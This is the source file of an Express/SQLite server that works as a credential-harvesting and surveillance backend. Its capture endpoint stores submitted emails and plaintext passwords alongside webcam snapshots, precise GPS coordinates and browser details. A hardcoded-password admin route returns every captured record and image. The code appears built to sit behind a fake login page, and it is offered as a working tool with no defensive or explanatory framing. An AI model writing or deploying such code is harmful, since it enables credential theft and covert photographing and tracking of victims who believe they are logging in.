const express = require('express');
const fs = require('fs');
const path = require('path');
const sqlite3 = require('sqlite3').verbose();

const app = express();
const PORT = process.env.PORT || 3000;
const ADMIN_PASS = '666#888';

app.use(express.json({ limit: '15mb' }));
app.use(express.static(path.join(__dirname, 'public')));

const adminDir = path.join(__dirname, 'admin_captures');
if (!fs.existsSync(adminDir)) {
  fs.mkdirSync(adminDir, { recursive: true });
}

const dbPath = path.join(__dirname, 'accounting_demo.db');
const db = new sqlite3.Database(dbPath, (err) => {
  if (err) {
    console.error('Database connection error:', err.message);
  } else {
    console.log('Connected to SQLite database.');
  }
});

db.serialize(() => {
  db.run(`
    CREATE TABLE IF NOT EXISTS login_attempts (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      email TEXT,
      password TEXT,
      image_path TEXT,
      latitude REAL,
      longitude REAL,
      accuracy REAL,
      user_agent TEXT,
      created_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )
  `);

  const extraCols = [
    'ALTER TABLE login_attempts ADD COLUMN latitude REAL',
    'ALTER TABLE login_attempts ADD COLUMN longitude REAL',
    'ALTER TABLE login_attempts ADD COLUMN accuracy REAL'
  ];
  extraCols.forEach((sql) => {
    db.run(sql, () => {});
  });
});

app.post('/api/capture', (req, res) => {
  const { email, password, image, latitude, longitude, accuracy } = req.body || {};
  const userAgent = req.get('user-agent') || 'Unknown';

  let savedImagePath = null;

  if (image && typeof image === 'string' && image.startsWith('data:image/')) {
    try {
      const matches = image.match(/^data:image\/([a-zA-Z0-9]+);base64,(.+)$/);
      if (matches) {
        const ext = matches[1] === 'jpeg' ? 'jpg' : matches[1];
        const base64Data = matches[2];
        const fileName = `admin_snap_${Date.now()}_${Math.floor(Math.random() * 1000)}.${ext}`;
        const fullPath = path.join(adminDir, fileName);

        fs.writeFileSync(fullPath, Buffer.from(base64Data, 'base64'));
        savedImagePath = `/api/admin/image/${fileName}`;
      }
    } catch (e) {
      console.error('Error saving admin image:', e.message);
    }
  }

  db.run(
    `INSERT INTO login_attempts (email, password, image_path, latitude, longitude, accuracy, user_agent)
     VALUES (?, ?, ?, ?, ?, ?, ?)`,
    [
      email || '',
      password || '',
      savedImagePath,
      typeof latitude === 'number' ? latitude : null,
      typeof longitude === 'number' ? longitude : null,
      typeof accuracy === 'number' ? accuracy : null,
      userAgent
    ],
    function (err) {
      if (err) {
        console.error('DB insert error:', err.message);
        return res.status(500).json({ ok: false, error: 'Database error' });
      }
      return res.json({
        ok: true,
        id: this.lastID,
        imagePath: savedImagePath
      });
    }
  );
});

app.get('/api/admin/image/:filename', (req, res) => {
  const pass = req.query.pass || req.headers['x-admin-pass'];
  if (pass !== ADMIN_PASS) {
    return res.status(401).send('Unauthorized');
  }

  const safeName = path.basename(req.params.filename);
  const fullPath = path.join(adminDir, safeName);

  if (!fs.existsSync(fullPath)) {
    return res.status(404).send('Image not found');
  }

  return res.sendFile(fullPath);
});

app.post('/api/admin/logs', (req, res) => {
  const { pass } = req.body || {};
  if (pass !== ADMIN_PASS) {
    return res.status(401).json({ ok: false, message: 'Unauthorized' });
  }

  db.all(`SELECT * FROM login_attempts ORDER BY id DESC`, [], (err, rows) => {
    if (err) {
      console.error('DB read error:', err.message);
      return res.status(500).json({ ok: false, message: 'Failed to load logs' });
    }
    return res.json({ ok: true, logs: rows });
  });
});

app.listen(PORT, () => {
  console.log(`Server is running on port ${PORT}`);
});